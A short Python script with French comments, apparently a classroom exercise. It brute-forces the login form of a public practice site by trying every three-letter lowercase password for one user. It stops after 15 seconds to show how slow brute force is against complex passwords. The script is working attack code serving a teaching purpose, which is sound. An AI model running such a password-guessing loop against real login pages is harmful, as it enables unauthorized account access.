
import urllib.request
import urllib.parse
import http.cookiejar
import itertools
import string
import time

url = "https://the-internet.herokuapp.com/authenticate"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

# Teste toutes les combinaisons de 3 lettres minuscules (aaa, aab, aac...)
alphabet = string.ascii_lowercase
debut = time.time()
essais = 0

print("Lancement du brute force (Ctrl + C pour arrêter)...")

for combinaison in itertools.product(alphabet, repeat=3):
    mdp = "".join(combinaison)
    essais += 1
    data = urllib.parse.urlencode({"username": "tomsmith", "password": mdp}).encode()
    html = opener.open(url, data=data).read().decode()
    
    if "You logged into a secure area!" in html:
        print(f"SUCCES -> Mot de passe trouve : {mdp}")
        break
    else:
        print(f"Essai {essais} : {mdp} -> Echec")

    # Arrêt automatique après 15 secondes pour ne pas bloquer le TP
    if time.time() - debut > 15:
        print("\nTemps écoulé (15s) : le brute force est trop lent face à un mot de passe complexe !")
        break
